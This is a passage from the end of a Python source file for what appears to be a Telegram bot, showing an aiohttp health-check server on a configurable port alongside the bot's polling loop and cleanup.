    health_app = web.Application()
    health_app.router.add_get("/health", health)
    runner = web.AppRunner(health_app)
    await runner.setup()
    port = int(os.environ.get("PORT", "10000"))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info("Health server listening on port %s", port)

    try:
        await bot.delete_webhook(drop_pending_updates=True)
        await dp.start_polling(bot)
    finally:
        await runner.cleanup()
        await bot.session.close()


if __name__ == "__main__":
    asyncio.run(main())
